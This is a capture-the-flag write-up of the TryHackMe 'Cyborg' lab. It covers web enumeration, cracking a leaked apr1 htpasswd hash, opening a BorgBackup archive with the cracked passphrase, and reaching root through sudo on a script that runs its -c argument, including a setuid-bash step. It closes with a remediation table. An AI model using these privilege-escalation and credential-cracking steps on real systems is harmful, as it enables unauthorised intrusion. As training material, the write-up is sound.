# TryHackMe — Cyborg

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu 16.04) |
| **Date** | 2026-12-17 |
| **Skills** | Web directory enumeration, Apache `htpasswd` (apr1) cracking, BorgBackup repository extraction, credentials in a backup, sudo on a custom script → command injection |

> Flags are redacted, following TryHackMe's write-up guidelines.

## Summary

A web server leaks a Squid proxy **`.htpasswd`** file (an `$apr1$` hash) and a downloadable **`archive.tar`**. The hash cracks to a password that is also the passphrase of a **BorgBackup** repository inside the archive. Extracting the backup reveals a second user's SSH password. That user can run a **custom backup script as root via sudo**, and the script executes an attacker-controlled `-c` argument, which gives root.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
sudo nmap -p 22,80 -sV -sC -oN services.txt <TARGET>
```

| Port | Service | Notes |
|---|---|---|
| 22 | OpenSSH 7.2p2 (Ubuntu) | No credentials yet |
| 80 | Apache 2.4.18 | Default Apache "It works" page |

## 2. Web enumeration

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -o web.txt
```

Two interesting paths:

- **`/admin/`** — an "Admin Shoutbox". The messages mention a **Squid proxy**, config files "laying about", and a personal **backup called `music_archive`**. There's a **Download** button that serves an `archive.tar`.
- **`/etc/`** — a browsable directory with `squid/`, holding **`passwd`** and **`squid.conf`**.

`/etc/squid/passwd` is an Apache htpasswd file:

```
music_archive:$apr1$<REDACTED>
```

`squid.conf` just confirms the proxy uses that file for Basic auth (`auth_param basic ... /etc/squid/passwd`) — so these are **proxy credentials, not system credentials**.

> **Dead end:** I first tried these creds over SSH — `Permission denied`. An htpasswd entry authenticates an HTTP service (here the Squid proxy); `music_archive` isn't a Linux user. Service creds aren't automatically system creds. The real use of this password turns out to be the backup passphrase (below).

## 3. Cracking the apr1 hash

`$apr1$` is the Apache MD5 (md5crypt) format. John detects it automatically:

```bash
echo 'music_archive:$apr1$<REDACTED>' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
```

## 4. The BorgBackup repository

Download and extract the archive (into its own directory, since it's untrusted):

```bash
mkdir loot && tar -xf archive.tar -C loot
find loot -name config      # locate the repo root (the folder holding config + README)
```

The extracted tree is a **BorgBackup** repository (`config`, `README` saying *"This is a Borg Backup repository"*, `data/`, `hints.*`, `index.*`). Borg encrypts the repo with a passphrase — which is the **cracked `music_archive` password**:

```bash
borg list loot/home/field/dev/final_archive
# passphrase: <the cracked password>  ->  archive: music_archive
borg extract loot/home/field/dev/final_archive::music_archive
```

This restores `home/alex/`. `Desktop/secret.txt` is a troll ("shoutout to all the people who got to this stage"), but `alex`'s notes hold a real password:

```
alex:<REDACTED>
```

```bash
ssh alex@<TARGET>   # user flag in alex's home
```

## 5. Privilege escalation — sudo on a custom script

```bash
sudo -l
# (ALL : ALL) NOPASSWD: /etc/mp3backups/backup.sh
```

`alex` can run `/etc/mp3backups/backup.sh` as root. It's a **custom script**, so it won't be in GTFOBins — read it:

```bash
cat /etc/mp3backups/backup.sh
```

The relevant lines:

```bash
while getopts c: flag
do
   case "${flag}" in
    c) command=${OPTARG};;
   esac
done
...
cmd=$($command)      # runs whatever -c passed, as root
echo $cmd
```

The script takes a `-c` option and **executes its value as a command**. Since the whole script runs as root via sudo, that command runs as root:

```bash
sudo /etc/mp3backups/backup.sh -c "cat /root/root.txt"
```

The quotes matter: without them, `getopts` takes only `cat` and the path becomes a stray argument, so `$(cat)` reads nothing. Quoted, the full command runs and the root flag prints. For a proper shell instead, `-c "chmod +s /bin/bash"` then `/bin/bash -p` works too.

## Attack chain

```
nmap → Apache :80
     → gobuster → /admin (shoutbox: Squid + "music_archive" backup) + /etc
     → /etc/squid/passwd (apr1 htpasswd) → john → music_archive password
     → /admin download → archive.tar → BorgBackup repo
     → borg list/extract (passphrase = cracked password) → alex SSH password
     → ssh alex → user.txt
     → sudo -l: /etc/mp3backups/backup.sh → -c command injection → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Sensitive files served by the web server (`/etc/squid/passwd`, `archive.tar`) | Don't expose config/backups via the web root; restrict directory listing |
| Password reused as the Borg passphrase | Don't reuse a weak, crackable password for backup encryption |
| Credentials stored in a restored backup | Keep secrets out of backups, or encrypt them separately |
| `sudo` on a script that runs arbitrary input | Never pass user input to command execution; scope sudo to a fixed, safe command with no `-c`-style passthrough |

## Lessons learned

- **Service creds ≠ system creds.** The htpasswd password was for the Squid proxy, not SSH; its real purpose was the Borg passphrase.
- **Read the shoutbox.** The `/admin` messages named the Squid proxy and the `music_archive` backup — both central to the path.
- **Identify a backup by its structure.** `config` + `README` + `data/` + `hints`/`index` is a BorgBackup repo; `borg list`/`extract` with the passphrase opens it.
- **Red herrings exist.** The script backs up `.mp3` files with `tar`; they're never executed, so planting a "malicious mp3" leads nowhere. The real bug was the `-c` argument.
- **Custom sudo script → read it, don't GTFOBins it.** GTFOBins only covers known binaries; a bespoke script has to be audited by hand for how it uses input, other binaries, or writable files.
- **Quoting matters.** `-c "cat /root/root.txt"` works; unquoted, `getopts` only captured `cat`.
